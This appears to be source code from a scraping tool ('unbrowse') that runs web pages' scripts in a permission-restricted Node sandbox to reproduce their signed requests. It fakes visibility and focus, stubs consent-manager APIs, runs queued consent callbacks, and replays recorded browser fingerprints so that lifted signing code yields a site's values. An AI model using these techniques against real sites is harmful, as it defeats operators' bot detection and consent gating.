// A page that declares initial chunks (`__LOADABLE_REQUIRED_CHUNKS__`, loadable's contract) expects their components
// to be available synchronously on the first render, i.e. their module factories already evaluated. A browser gets
// there because its entry reaches them in its own order; a harness that registered the chunks but has not evaluated
// them yet meets a module mid-cycle, and a circular import reads a binding before initialization. Evaluate the
// declared initial chunks here, dependencies first, before the page's events — the runtime's own graph, no module id
// hard-coded.
const warmInitial = () => {
  if (spec.bootAll) return;
  const warmStarted = Date.now();
  let want = [];
  try { want = JSON.parse(String(g.__LOADABLE_REQUIRED_CHUNKS__ || '[]')); } catch (e) { want = []; }
  // Loadable's client reads the same list from the page's data block; take it the same way when the global is unset.
  if (!want || !want.length) {
    try {
      const m = /<script[^>]+id=["']__LOADABLE_REQUIRED_CHUNKS__["'][^>]*>([\s\S]*?)<\/script>/i.exec(spec.html || '');
      if (m) want = JSON.parse(m[1]);
    } catch (e) { want = []; }
  }
  const names = new Set((want || []).map(String));
  if (!names.size) return;
  const groups = [];
  const factories = new Map();
  for (const k of Object.keys(g)) {
    let arr; try { arr = g[k]; } catch (e) { continue; }
    if (!arr || !arr.__ub_chunks || !arr.__ub_require) continue;
    for (const c of arr.__ub_chunks) {
      if (!c.names.some((n) => names.has(n))) continue;
      groups.push({ ids: c.ids, req: arr.__ub_require });
      for (const id of c.ids) { const f = arr.__ub_require.m && arr.__ub_require.m[id]; if (f) factories.set(String(id), f); }
    }
  }
  if (!groups.length) return;
  const deps = (f) => {
    const out = new Set();
    const src = f && (f.__ub_src || String(f));
    if (!src) return [];
    const head = /^\s*(?:async\s*)?(?:function\s*)?\(([^)]*)\)/.exec(src);
    const params = head ? head[1].split(',') : [];
    const rn = String(params[2] || '').trim();
    const scan = (re) => { let m; while ((m = re.exec(src))) out.add(m[1]); };
    if (/^[A-Za-z_$][\w$]*$/.test(rn)) { try { scan(new RegExp('\\b' + rn.replace(/\$/g, '\\$') + '\\(\\s*(\\d{1,7})\\s*\\)', 'g')); } catch (e) {} }
    try { scan(/\b__webpack_require__\(\s*(\d{1,7})\s*\)/g); } catch (e) {}
    return Array.from(out);
  };
  const state = new Map();
  const order = [];
  const visit = (id, f) => {
    if (state.get(id)) return;
    state.set(id, 1);
    for (const d of deps(f)) { if (factories.has(String(d))) visit(String(d), factories.get(String(d))); }
    state.set(id, 2);
    order.push(String(id));
  };
  for (const c of groups) for (const id of c.ids) { if (factories.has(String(id))) visit(String(id), factories.get(String(id))); }
  const owner = new Map();
  for (const c of groups) for (const id of c.ids) if (!owner.has(String(id))) owner.set(String(id), c.req);
  let ok = 0, bad = 0, first = '';
  for (const id of order) {
    const r = owner.get(String(id));
    if (!r || !r.m || !has(r.m, id) || (r.c && has(r.c, id))) continue;
    try { r(id); ok += 1; }
    catch (e) { bad += 1; if (!first) first = id + ': ' + String((e && e.message) || e); }
  }
  if (process.env.UNBROWSE_SIGN_DEBUG) { try { process.stderr.write('[mods] warm ok=' + ok + ' bad=' + bad + ' in ' + (Date.now() - warmStarted) + ' ms' + (first ? ' first=' + first.slice(0, 160) : '') + '\n'); } catch (e) {} }
};
const bootOrder = () => {
  const byUrl = new Map();
  for (const s of scripts) { try { byUrl.set(new URL(s.url, spec.pageUrl).href, s.body); } catch (e) { byUrl.set(s.url, s.body); } }
  const list = [];
  const seen = new Set();
  let named = false;
  for (const t of tags) {
    if (t.tag !== 'script') continue;
    // A block the page carries as data (`application/json`, `application/ld+json`, a template) is not executed by a
    // browser, and its text is what the page's code reads from the element: run, it is only a syntax error.
    const type = String(t.attrs.type || '').toLowerCase().split(';')[0].trim();
    const runs = !type || /javascript|ecmascript|module/.test(type);
    if (!runs) continue;
    // A `<script type="module">` runs as a module, with its own scope and its imports linked: a bundler's shared
    // vendor chunk is a module with no `export` of its own, and running it as a classic script puts its bindings in
    // the page's global where they are undefined (Etsy's `chunk-a-vendor` read `p.createElement` and stopped the app).
    const asModule = /module/.test(type);
    if (t.attrs.src) {
      let abs = String(t.attrs.src);
      try { abs = new URL(abs, spec.pageUrl).href; } catch (e) {}
      if (byUrl.has(abs) && !seen.has(abs)) { seen.add(abs); named = true; list.push({ url: abs, body: byUrl.get(abs), module: asModule }); }
    } else if (t.close < spec.html.length && spec.html.slice(t.end, t.close).trim()) {
      const url = asModule ? spec.pageUrl + '#inline-' + list.length : 'inline:' + list.length;
      list.push({ url, body: spec.html.slice(t.end, t.close), module: asModule });
    }
  }
  // A script the document does not name is a lazy chunk, and a browser runs it only when the page asks for it. Run it
  // at boot and the page's own router finds it already registered, resolves it synchronously, and evaluates a module
  // out of its dependency order (a circular import then reads a binding before initialization). The page's loader
  // asks for it through `runScript` when it needs it. A program-shaped run is the exception: its scripts are the
  // evidence it was built from (`bootAll`), not a page's live chunk graph, so every one of them runs.
  // A document that names none of the bundle's scripts is the bundle itself (a test's page, a program's evidence):
  // there is nothing else to run, so run all of it. A document that names some is a live page, and the rest is its
  // own lazy graph, which its loader asks for when it needs it.
  if (spec.bootAll || !named) for (const [url, body] of byUrl) if (!seen.has(url)) list.push({ url, body });
  return list;
};
vm.createContext(g);
try { const own = installShims(g); g.Buffer = own.Buffer; g.crypto.createHash = own.crypto.createHash; g.crypto.createHmac = own.crypto.createHmac; } catch (e) { errors += 1; if (errs.length < 8) errs.push('shims: ' + String((e && e.message) || e)); }
// What a page's script asks of a prototype it cannot see the property on: `Object.getOwnPropertyDescriptor(Proto, 'x')`
// answering undefined. A DOM library may hold the accessor one prototype up (happy-dom keeps `currentScript` on
// `Document.prototype` while the document's own prototype is `HTMLDocument.prototype`), and a vendor that wraps a
// property reads the descriptor rather than the value — so it throws on the first one and the page's own modules never
// run. Wrapped inside the page's own realm (its `Object` is not this one), one run names every such read and answers it
// from the prototype it lives on, so the page keeps going instead of stopping at the first.
let descMissing = [];
try {
  const seen = vm.runInContext(`(() => {
    const gopd = Object.getOwnPropertyDescriptor;
    const missing = [];
    Object.getOwnPropertyDescriptor = function (obj, name) {
      const d = gopd.call(Object, obj, name);
      if (d !== undefined) return d;
      const who = String((obj && obj.constructor && obj.constructor.name) || typeof obj);
      // A page that instruments DOM *constructors* asks the constructor for a property its instances have
      // (Object.getOwnPropertyDescriptor(HTMLDocument, 'currentScript')): the answer is on the constructor's
      // prototype, so that is searched too, before the read is given up on.
      const holders = [];
      for (let p = obj && Object.getPrototypeOf(obj); p; p = Object.getPrototypeOf(p)) holders.push(p);
      try { if (typeof obj === 'function' && obj.prototype) for (let p = obj.prototype; p; p = Object.getPrototypeOf(p)) holders.push(p); } catch (e) {}
      for (const p of holders) {
        const up = gopd.call(Object, p, name);
        if (up !== undefined) { missing.push(who + '.' + String(name)); return up; }
      }
      if (obj && typeof obj === 'object' && name in obj) missing.push(who + '.' + String(name) + '(inherited)');
      return undefined;
    };
    return missing;
  })()`, g);
  descMissing = seen || [];
} catch (e) {}
// The answer is written on the clock, not after the scripts finish: a chunk that never loads must not cost the call
// its output (what the page did say so far is the answer). The window slides with each call, up to the hard cap —
// and it starts after the page has booted, so a slow boot (a page with a hundred chunks) is not cut off mid-way.
// A backstop covers a boot that hangs (a consent iframe that never answers): the partial page is still an answer.
const backstop = setTimeout(done, spec.settleMs + 64000);
(async () => {
  const bootStarted = Date.now();
  let bootRan = 0;
  for (const s of bootOrder()) {
    bootRan += 1;
    try {
      if (process.env.UNBROWSE_SIGN_DEBUG) { try { process.stderr.write('[boot] ' + s.url + '\n'); } catch (e) {} }
      noteUsed(s.url);
      // The page is still booting: keep the answer's quiet window from firing in the middle of its own scripts.
      if (settleTimer) clearTimeout(settleTimer);
      if (s.module) {
        // A module's scope is its own; its imports link through the same line as the page's fetches.
        await loadModule(String(s.url), String(s.body));
        watchChunks();
        continue;
      }
      // `import()` is a keyword a script cannot be parsed with, and `import.meta` a module's. Both become calls this
      // harness answers: the chunk comes over the same line as a fetch, and runs here.
      const body = String(s.body).replace(/\bimport\s*\(/g, '__ubImport(').replace(/\bimport\.meta\b/g, '__ubMeta');
      vm.runInContext(body, g, { filename: s.url, timeout: spec.scriptMs });
      watchChunks();
    } catch (e) {
      try {
        // A classic run fails on a module (`export`, `import`, `import.meta`), and also on a bundle whose syntax only
        // a module grammar accepts (`Invalid or unexpected token` from a top-level `import`). Try it as one.
        const said = String((e && e.message) || e);
        if (!/export|import|module|Invalid or unexpected token|Unexpected token/i.test(said)) {
          // A page's own script threw at runtime — a tag's `insertBefore`, a missing global: that is the page's
          // business, not the end of the answer. Record it and let the rest of the page boot; a single third-party
          // tag must not take the app's own scripts with it.
          errors += 1;
          if (errs.length < 8) errs.push(s.url + ' :: ' + why(e));
          continue;
        }
        await loadModule(s.url, String(s.body));
      } catch (e2) { errors += 1; if (errs.length < 8) errs.push(s.url + ' :: ' + why(e2)); }
    }
  }
  // The document is ready, and then loaded: the events a page's own start-up listens for.
  if (process.env.UNBROWSE_SIGN_DEBUG) { try { process.stderr.write('[boot] ran ' + bootRan + ' scripts in ' + (Date.now() - bootStarted) + ' ms\n'); } catch (e) {} }
  // The page has booted: the quiet window starts now, and a hard cap after it, so a slow boot is answered, not cut off.
  clearTimeout(backstop);
  arm();
  setTimeout(done, spec.settleMs + 4000);
  // The page's first render assumes its declared initial chunks are evaluated: hand it that state, in its own graph's
  // order, before its events run.
  if (!spec.bootAll) warmInitial();
  if (process.env.UNBROWSE_SIGN_DEBUG) { try { process.stderr.write('[boot] DOMContentLoaded\n'); } catch (e) {} }
  g.document.readyState = 'complete';
  fire('DOMContentLoaded');
  if (typeof g.onload === 'function') { try { g.onload({ type: 'load' }); } catch (e) { errors += 1; } }
  fire('load');
  if (typeof g.document.onload === 'function') { try { g.document.onload({ type: 'load' }); } catch (e) { errors += 1; } }
  // The page has booted and its load event has fired: nudge it once now and once after a tick, as a reader scrolling
  // into view would. A page that fetches on scroll makes its call; the settle window waits for it.
  readerNudge();
  setTimeout(readerNudge, 150);
  // A page in a browser is visible and focused: a data layer gated on visibility or focus runs then, and this page is
  // as visible as a headless browser's own.
  try { Object.defineProperty(g.document, 'visibilityState', { get: () => 'visible', configurable: true }); g.document.hidden = false; } catch (e) {}
  try { if (typeof g.document.hasFocus === 'function') g.document.hasFocus = () => true; } catch (e) {}
  try { if (typeof g.focus === 'function') g.focus(); } catch (e) {}
  try {
    const FocusEvent = g.Event || function (type) { return { type: type }; };
    g.document.dispatchEvent(new FocusEvent('visibilitychange'));
    g.dispatchEvent(new FocusEvent('focus'));
  } catch (e) {}
  // A standard consent surface: a page gated on a CMP's callback waits for `__tcfapi`/`__gpp`. Report the consent the
  // walk already had — the cookies the browser's page held — never a new grant: the owner's consent is the walk's, and
  // a page that was denied stays denied.
  try {
    const consentPairs = () => String((g.document && g.document.cookie) || '').split(';').map((p) => { const i = p.indexOf('='); return i > 0 ? [p.slice(0, i).trim(), p.slice(i + 1).trim()] : null; }).filter(Boolean);
    const consentCookie = (names) => { for (const [k, v] of consentPairs()) { if (names.some((n) => k.toLowerCase().indexOf(n) >= 0)) return v; } return ''; };
    if (typeof g.__tcfapi !== 'function') {
      g.__tcfapi = (command, version, callback) => {
        try {
          const tc = consentCookie(['euconsent', 'consent', 'optanonconsent']);
          if (typeof callback === 'function') callback({ cmpStatus: 'loaded', tcString: tc, eventStatus: 'tcloaded', gdprApplies: true, purpose: { consents: {} }, vendor: { consents: {} } }, true);
        } catch (e) {}
      };
    }
    if (typeof g.__gpp !== 'function') {
      g.__gpp = (command, callback) => {
        try {
          const gpp = consentCookie(['gpp', 'gppstring', 'usnat']);
          if (typeof callback === 'function') callback({ gppString: gpp, gppVersion: '1.1', gppsid: [], apiVersion: '1.1', eventName: 'signalstatus', data: {}, applicableSections: [] }, true);
        } catch (e) {}
      };
    }
  } catch (e) {}
  // A consent manager registers the page's callbacks on `ready(fn)` and runs them when its own third-party bundle
  // answers, usually through an iframe this sandbox has no channel to. The queue then waits forever, and a data layer
  // that only fetches once consent is up never fetches (Etsy's search: one callback queued, none run). Running them is
  // what `ready` means — the CMP is up — not a grant: the consent reported beside it is still the walk's own, and
  // nothing optional is set. A callback the page cannot take is swallowed, never counted as the page's error.
  const drainGates = () => {
    for (const k of Object.keys(g)) {
      if (!/consent|tcf|gpp|cmp|funding|airgap/i.test(k)) continue;
      let gate; try { gate = g[k]; } catch (e) { continue; }
      if (!gate || typeof gate.ready !== 'function') continue;
      let q; try { q = gate.readyQueue || gate.queue || gate.waiting; } catch (e) { continue; }
      if (!Array.isArray(q) || !q.length) continue;
      const waiting = q.splice(0, q.length);
      for (const f of waiting) { try { f(); } catch (e) { if (process.env.UNBROWSE_SIGN_DEBUG) { try { process.stderr.write('[gate] ' + k + ' callback threw: ' + String((e && e.message) || e) + '\n'); } catch (_) {} } } }
      if (process.env.UNBROWSE_SIGN_DEBUG) { try { process.stderr.write('[gate] ran ' + waiting.length + ' callback(s) queued on ' + k + '\n'); } catch (e) {} }
    }
  };
  drainGates();
  setTimeout(drainGates, 50);
  setTimeout(drainGates, 400);
  // What the page is waiting on, when the caller asks: a bounded summary of its own state, for a gate that is not a
  // missing API but a flag, a root, or a consent string.
  if (process.env.UNBROWSE_SIGN_DEBUG) {
    try {
      const storeKeys = (store) => { const out = []; try { const n = store && store.length || 0; for (let i = 0; i < Math.min(n, 40); i++) { const k = store.key(i); if (k) out.push(k); } } catch (e) {} return out; };
      // What the page has and what it is waiting on: the elements at the top of the body, and the consent globals a
      // gate registers (one that exposes `ready` is where a page's boot waits for a third party). The body's shape says
      // whether the carried markup kept the mount the page's app renders into; nothing here names a site.
      const gated = Object.keys(g).filter((k) => /consent|tcf|gpp|cmp|funding|airgap/i.test(k)).slice(0, 20);
      const kids = [];
      try {
        const body = g.document.body;
        const first = body && body.children;
        const n = first && first.length || 0;
        for (let i = 0; i < Math.min(n, 12); i++) { const el = first[i]; if (el) kids.push(String(el.tagName || '?').toLowerCase() + (el.id ? '#' + el.id : '')); }
      } catch (e) {}
      const summary = {
        url: (g.location && g.location.href) || '',
        visibility: (g.document && g.document.visibilityState) || '',
        cookies: String((g.document && g.document.cookie) || '').split(';').map((p) => p.split('=')[0].trim()).filter(Boolean).slice(0, 40),
        local: storeKeys(g.localStorage),
        session: storeKeys(g.sessionStorage),
        root: !!(g.document && g.document.getElementById && g.document.getElementById('root')),
        bodyKids: kids,
        consent: gated,
        // A gate that takes callbacks and has not run them: the page's boot is waiting on a third party (a consent
        // iframe, a challenge widget) that this sandbox has no way to answer. The count is what tells a queued boot
        // from a page that simply has the global.
        waitingOn: gated.filter((k) => { try { return typeof g[k].ready === 'function'; } catch (e) { return false; } })
          .map((k) => {
            try {
              const q = g[k] && (g[k].readyQueue || g[k].queue || g[k].waiting);
              return Array.isArray(q) ? k + ':' + q.length : k + ':?';
            } catch (e) { return k + ':?'; }
          }),
      };
      process.stderr.write('[page-state] ' + JSON.stringify(summary) + '\n');
    } catch (e) {}
  }
})();

"#;

/// The DOM module a sandbox child should load. Resolved here, in the node's environment, because the child's own HOME
/// may be a scratch one (the bank runs the node with its home in a temporary directory, and a child looking for
/// `$HOME/.unbrowse/dom` there finds nothing and silently boots on the shim).
pub(crate) fn dom_module() -> Option<String> {
    let mut paths: Vec<String> = Vec::new();
    if let Ok(p) = std::env::var("UNBROWSE_DOM_MODULE") {
        if !p.trim().is_empty() {
            paths.push(p);
        }
    }
    if let Ok(home) = std::env::var("HOME") {
        paths.push(format!("{home}/.unbrowse/dom/node_modules/happy-dom"));
        paths.push(format!("{home}/.local/share/unbrowse/dom/node_modules/happy-dom"));
    }
    paths.into_iter().find(|p| std::path::Path::new(p).is_dir())
}

pub(crate) fn runtime() -> Option<String> {
    std::env::var("SIGNING_PROGRAM").ok().filter(|p| !p.trim().is_empty()).or_else(|| {
        // The owner's own JS runtime, when it is on the path: the same arrangement as the browser program.
        let found = Command::new("sh").args(["-c", "command -v node"]).output().ok().filter(|o| o.status.success())?;
        let path = String::from_utf8_lossy(&found.stdout).trim().to_string();
        (!path.is_empty()).then_some(path)
    })
}

/// Whether this machine can run a bundle at all: it has a runtime, and one that can be held (`contained`).
pub fn available() -> bool {
    runtime().is_some_and(|r| permits(&r).is_some())
}

/// Why this machine runs no page's code, where it runs none: it has no runtime, or the one it has can't be held
/// (`permits`). What a learn's note and a call's fallback say, so neither tells an owner with an older Node that it has
/// none.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Unheld {
    NoRuntime,
    TooOld,
}

impl Unheld {
    /// The reason, as a node says it to an agent and in its log.
    pub fn said(self) -> &'static str {
        match self {
            Unheld::NoRuntime => "this machine has no JavaScript runtime to run the page's code in",
            Unheld::TooOld => "this machine's JavaScript runtime can't be held to the page's code (no child process, no network): running a page's code needs Node 25 or later",
        }
    }
}

/// Why no page's code is run here ([`Unheld`]), or None where it can be ([`available`]).
pub fn unheld() -> Option<Unheld> {
    unheld_for(runtime().as_deref())
}

fn unheld_for(runtime: Option<&str>) -> Option<Unheld> {
    let Some(runtime) = runtime.filter(|r| program_of(r).is_some()) else { return Some(Unheld::NoRuntime) };
    permits(runtime).is_none().then_some(Unheld::TooOld)
}

/// The flags every sandbox child is started with, the trial of a runtime (`permits`) and the run itself
/// (`contained`) alike, so the one can never be held to less than the other: Node's permission model (no filesystem,
/// child process, worker, network, inspector, WASI or native code but what a flag grants, and none is granted but a
/// folder to read), and no `node:sqlite`, which that model does not cover: it opens and makes database files anywhere.
/// The bank's two scripts carry the same (`the_bank_tries_a_runtime_as_the_sandbox_does`).
const HELD: [&str; 2] = ["--permission", "--no-experimental-sqlite"];

/// What a runtime started with `HELD` is tried at, by itself: it exits 0 when it has the permission model, may start
/// no child process, has no SQLite of its own, and is refused a connection. Port 9 answers no one: a runtime that is
/// denied the network says so before it gets that far. One line, the same in the bank's two scripts.
const TRIED: &str = r#"if(!process.permission||process.permission.has("child")||process.getBuiltinModule("node:sqlite"))process.exit(1);var denied=function(e){process.exit(e&&e.code==="ERR_ACCESS_DENIED"?0:1)};try{require("net").connect(9,"127.0.0.1").on("error",denied).on("connect",function(){process.exit(1)})}catch(e){denied(e)}"#;

/// The program a runtime's name stands for now: where it really is, how big it is and when it was last changed. A
/// bare name is looked for on the path, as the system would.
fn program_of(runtime: &str) -> Option<(std::path::PathBuf, u64, Option<std::time::SystemTime>)> {
    let named = std::path::Path::new(runtime);
    let found = if named.components().count() > 1 {
        named.to_path_buf()
    } else {
        std::env::split_paths(&std::env::var_os("PATH")?).flat_map(|dir| [dir.join(runtime), dir.join(format!("{runtime}.exe"))]).find(|p| p.is_file())?
    };
    let real = found.canonicalize().ok()?;
    let meta = std::fs::metadata(&real).ok()?;
    Some((real, meta.len(), meta.modified().ok()))
}

/// The program to run for a runtime that can be held, or None: it has Node's permission model (`--permission`: no
/// filesystem, child process or worker but what a flag grants), under it the network is closed too, and it starts
/// without its own SQLite (`HELD`, `TRIED`). Node 25 and later; 22.13 to 24 have the model and leave the network
/// open, and what a script that got out can reach there is every service on this machine. Asked of the runtime
/// itself by trying it, whatever it is called: which release denies what is its business, Node goes by other names
/// (`nodejs`), and a runtime that takes a flag and doesn't enforce it is not one that has it. Asked once for each
/// program a name leads to (`program_of`): a name re-pointed at another release is asked again, and the program that
/// was tried is the one that is run.
fn permits(runtime: &str) -> Option<std::path::PathBuf> {
    type Program = (std::path::PathBuf, u64, Option<std::time::SystemTime>);
    static ASKED: std::sync::Mutex<Vec<(Program, bool)>> = std::sync::Mutex::new(Vec::new());
    let program = program_of(runtime)?;
    let mut asked = ASKED.lock().unwrap_or_else(|e| e.into_inner());
    let known = match asked.iter().find(|(p, _)| *p == program) {
        Some((_, known)) => *known,
        None => {
            let known = bare(&program.0).args(HELD).args(["-e", TRIED]).stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null()).status().is_ok_and(|s| s.success());
            if !known {
                eprintln!("   [sign] {} can't be denied child processes, the network and its own SQLite (Node 25 and later can): nothing could hold a script that left its context, so no page's code is run in it", program.0.display());
            }
            asked.push((program.clone(), known));
            known
        }
    };
    known.then_some(program.0)
}

/// The runtime with none of the node's environment (its keys and tokens, the owner's home, the runtime's own options):
/// only where programs are found, and what the harness itself reads.
fn bare(runtime: &std::path::Path) -> Command {
    let mut cmd = Command::new(runtime);
    cmd.env_clear();
    for kept in ["PATH", "SystemRoot", "UNBROWSE_DOM_MODULE", "UNBROWSE_SIGN_DEBUG"] {
        if let Some(v) = std::env::var_os(kept) {
            cmd.env(kept, v);
        }
    }
    cmd
}

/// A sandbox child's command: the runtime, started with nothing of the node's (`bare`), able to read `reads` and
/// nothing else, to write nothing, to start no process or worker, and to open no socket: a page's line to the node is
/// the child's own stdout and stdin (`serve`). None for a runtime that can't be denied these (`permits`): nothing is
/// run in it, and the caller falls back as it does with no runtime at all. Neither the context a script runs in nor
/// these flags is an isolate, by the runtime's own account of both: they are what stands behind a script that got
/// out, and why the node runs no site's page on its own (`door_pass_enabled`).
pub(crate) fn contained(runtime: &str, reads: &[std::path::PathBuf]) -> Option<Command> {
    let mut cmd = bare(&permits(runtime)?);
    cmd.args(HELD);
    for dir in reads {
        cmd.arg(format!("--allow-fs-read={}", dir.display()));
    }
    Some(cmd)
}

/// What a child that loads the DOM module at `dom` must be able to read: the `node_modules` it sits in, where its own
/// dependencies are (or the module alone, when it sits in none), by the path given and by the one it resolves to.
fn dom_reads(dom: &str) -> Vec<std::path::PathBuf> {
    let given = std::path::PathBuf::from(dom);
    let mut reads: Vec<std::path::PathBuf> = Vec::new();
    for at in [given.canonicalize().ok(), Some(given)].into_iter().flatten() {
        let root = at.parent().filter(|p| p.file_name().is_some_and(|n| n == "node_modules")).map(|p| p.to_path_buf()).unwrap_or(at);
        if !reads.contains(&root) {
            reads.push(root);
        }
    }
    reads
}

/// A name nobody can guess: 128 bits of the system's randomness.
pub(crate) fn random_name() -> std::io::Result<String> {
    let mut raw = [0u8; 16];
    getrandom::fill(&mut raw).map_err(|e| std::io::Error::other(e.to_string()))?;
    Ok(raw.iter().map(|b| format!("{b:02x}")).collect())
}

/// A folder for one run's files, which hold the session's cookies and what the page asks the node for: the owner's
/// alone (0700), under a name nobody can guess, so no one else on the machine can read it or be there first. By the
/// path the system resolves it to, which is how the runtime's permission flags name a folder.
pub(crate) fn scratch_dir(kind: &str) -> std::io::Result<std::path::PathBuf> {
    let dir = std::env::temp_dir().join(format!("unbrowse-{kind}-{}", random_name()?));
    unbrowse_files::private::dir_at(&dir)?;
    // Windows resolves to a `\\?\` path, which its runtimes don't all take as a script's; its temporary folder is no link.
    if cfg!(windows) { Ok(dir) } else { dir.canonicalize() }
}

/// Whether a door's own page may be run by the node on its own: a site's code, run on this machine with nobody
/// asking. Off unless the owner turns it on (`UNBROWSE_DOOR_PASS=1`), until that code runs in an isolate: what it runs
/// in today is a `vm` context under the runtime's permission flags (`contained`), and neither is one.
pub(crate) fn door_pass_enabled() -> bool {
    #[cfg(test)]
    if let Some(on) = DOOR_PASS_IN_TEST.with(|t| t.get()) {
        return on;
    }
    door_pass_on(std::env::var("UNBROWSE_DOOR_PASS").ok().as_deref())
}

/// The setting's rule: on at `1`, off at anything else and when unset.
pub(crate) fn door_pass_on(flag: Option<&str>) -> bool {
    flag.map(str::trim) == Some("1")
}

#[cfg(test)]
thread_local! {
    /// A test's own answer to `door_pass_enabled`, so none has to change the process's environment under another.
    pub(crate) static DOOR_PASS_IN_TEST: std::cell::Cell<Option<bool>> = const { std::cell::Cell::new(None) };
}

/// Runs a generated program in the page-shaped runtime: the same harness the page's own scripts run in (document,
/// window, storage, the recorded fingerprint and the answers the page read), with the program as the only script. A
/// program that copies a page's module gets the environment that module read, so a lifted computation answers what the
/// page answered. Answers the value the program wrote into its synthetic request, or why it didn't.
#[allow(clippy::too_many_arguments)]
pub fn run_program_on_page(program: &str, ctx: &serde_json::Value, fingerprint: &serde_json::Value, storage: &Storage, page_url: &str, html: &str, answers: &[crate::signing::Answer], scripts: &[(String, String)]) -> Result<String, String> {
    run_program_on_page_many(program, std::slice::from_ref(ctx), fingerprint, storage, page_url, html, answers, scripts)
        .and_then(|values| values.into_iter().next().filter(|v| !v.is_empty()).ok_or_else(|| "the program answered no value".to_string()))
}

/// The same, for every sample at once: the page's scripts boot **once**, and the program is called for each context in
/// that one runtime. This is the shape the verifier uses — a page boot per sighting was the cost that made a pick take
/// minutes. Answers one value per sample; a sample the program threw on is an empty string.
#[allow(clippy::too_many_arguments)]
pub fn run_program_on_page_many(program: &str, samples: &[serde_json::Value], fingerprint: &serde_json::Value, storage: &Storage, page_url: &str, html: &str, answers: &[crate::signing::Answer], scripts: &[(String, String)]) -> Result<Vec<String>, String> {
    let runtime = runtime().ok_or_else(|| "no signing runtime on this machine".to_string())?;
    let page = url::Url::parse(page_url).map_err(|e| e.to_string())?;
    let origin = page.origin().ascii_serialization();
    let path = "/__unbrowse_generated";
    let samples_json = serde_json::to_string(samples).map_err(|e| e.to_string())?;
    // A CommonJS shim and the primitives only inside the program's own scope: the page-shaped runtime stays a browser,
    // and a program that answers through `module.exports` still works.
    let body = format!(
        ";(function(){{var module={{exports:{{}}}},exports=module.exports;var md5=function(v){{return crypto.createHash('md5').update(String(v)).digest('hex')}},sha1=function(v){{return crypto.createHash('sha1').update(String(v)).digest('hex')}},sha256=function(v){{return crypto.createHash('sha256').update(String(v)).digest('hex')}},sha512=function(v){{return crypto.createHash('sha512').update(String(v)).digest('hex')}},hmacSha256=function(k,v){{return crypto.createHmac('sha256',String(k)).update(String(v)).digest('hex')}},base64=function(v){{return Buffer.from(String(v),'utf8').toString('base64')}},base64url=function(v){{return Buffer.from(String(v),'utf8').toString('base64url')}},hex=function(v){{return Buffer.from(String(v),'utf8').toString('hex')}};{program}\n;window.__ub_values=[];var __ub_samples={samples_json};\nfor(var __ub_i=0;__ub_i<__ub_samples.length;__ub_i++){{try{{var __ub_v=(typeof sign==='function')?sign(__ub_samples[__ub_i]):((typeof module.exports==='function')?module.exports(__ub_samples[__ub_i]):undefined);window.__ub_values.push(String(__ub_v));}}catch(e){{window.__ub_values.push('');}}}}\nfetch('{path}',{{method:'POST',headers:{{'x-generated':String(window.__ub_values[0]||'')}}}});}})();"
    );
    // The page's own scripts first, in load order, then the program: a global the page defines (a class, its own
    // encoder) exists for a program that calls it. This is the page's runtime as an opaque leaf; the verifier decides.
    let mut bundle: Bundle = scripts.to_vec();
    bundle.push((format!("{origin}{path}"), body));
    let asked = Request { method: "POST".into(), url: format!("{origin}{path}").parse().map_err(|e: url::ParseError| e.to_string())?, exchange: 0, headers: vec![], body: None };
    let signed = sign_in(Some(&runtime), settle_ms(), &bundle, page_url, &asked, "", storage, html, fingerprint, answers, None, true)
        .ok_or_else(|| "the page sandbox made no generated call".to_string())?;
    if !signed.values.is_empty() {
        return Ok(signed.values);
    }
    signed
        .headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("x-generated"))
        .map(|(_, v)| v.clone())
        .filter(|v| !v.is_empty() && v != "undefined")
        .map(|v| vec![v])
        .ok_or_else(|| "the program answered no value".to_string())
}

/// The harness a generated producer runs under: one standalone script, no page and no net. The program defines
/// `sign(ctx)` (or `module.exports = function (ctx)`) and answers one call's value from the context it is given.
/// Its capabilities are the arithmetic a signature needs — hashes, bytes, base64, URLs — and nothing else: no
/// network, no filesystem, no timers, no `require` beyond `crypto`/`buffer`. The page's own code is adversarial
/// input, so a program read from it runs here, where the worst it can do is answer wrongly (and be discarded).
const PROGRAM_HARNESS: &str = r#"
const fs = require('fs');
const vm = require('vm');
const program = fs.readFileSync(process.argv[2], 'utf8');
const spec = JSON.parse(fs.readFileSync(process.argv[3], 'utf8'));
const ctx = spec.ctx || {};
// The browser the page's own code saw, as the walk recorded it: a copied module reads the same navigator, screen,
// canvas and storage it read in the page, so its arithmetic is the page's. No site is named here; the walk is.
const F = spec.fingerprint || {};
const storage = spec.storage || {};
const quiet = () => {};
// Every read the program makes of the world outside its own arithmetic goes through here: the clock, randomness,
// the page's cookies and storage, the browser it runs in, the document. What it read is said back with its answer,
// and a read nothing here could answer is named, so a value that comes out wrong says what it was missing.
const reads = [];
const unanswered = [];
const read = (what, answered) => {
  if (reads.length < 60 && !reads.includes(what)) reads.push(what);
  if (!answered && unanswered.length < 30 && !unanswered.includes(what)) unanswered.push(what);
};
const el = () => ({ style: {}, setAttribute() {}, getAttribute() { return null; }, appendChild() {}, removeChild() {}, addEventListener() {}, removeEventListener() {}, getContext() { return null; }, innerHTML: '', textContent: '' });
const webglOf = () => ({
  getParameter: (n) => (F.webgl && F.webgl[String(n)] !== undefined ? F.webgl[String(n)] : null),
  getExtension: () => null, getSupportedExtensions: () => [], getShaderPrecisionFormat: () => ({ precision: 23, rangeMin: 127, rangeMax: 127 }),
});
const ctx2d = () => ({
  fillRect: quiet, fillText: quiet, strokeText: quiet, clearRect: quiet, beginPath: quiet, moveTo: quiet, lineTo: quiet, stroke: quiet, fill: quiet, arc: quiet,
  measureText: (t) => ({ width: String(t).length * 7 }),
  getImageData: () => ({ data: new Uint8ClampedArray(F.pixels || []), width: (F.pixelsAt && F.pixelsAt[0]) || 0, height: (F.pixelsAt && F.pixelsAt[1]) || 0 }),
  createImageData: (w, h) => ({ data: new Uint8ClampedArray(w * h * 4), width: w, height: h }),
});
const canvasEl = () => { const c = el(); c.width = 300; c.height = 150; c.getContext = (k) => (String(k).toLowerCase().indexOf('webgl') === 0 ? webglOf() : ctx2d()); c.toDataURL = () => (F.canvas && F.canvas[0]) || 'data:,'; c.toBlob = (f) => { try { f(null); } catch (e) {} }; return c; };
const create = (tag) => { const e = String(tag).toLowerCase() === 'canvas' ? canvasEl() : el(); e.tagName = String(tag).toUpperCase(); e.nodeName = e.tagName; e.nodeType = 1; return e; };
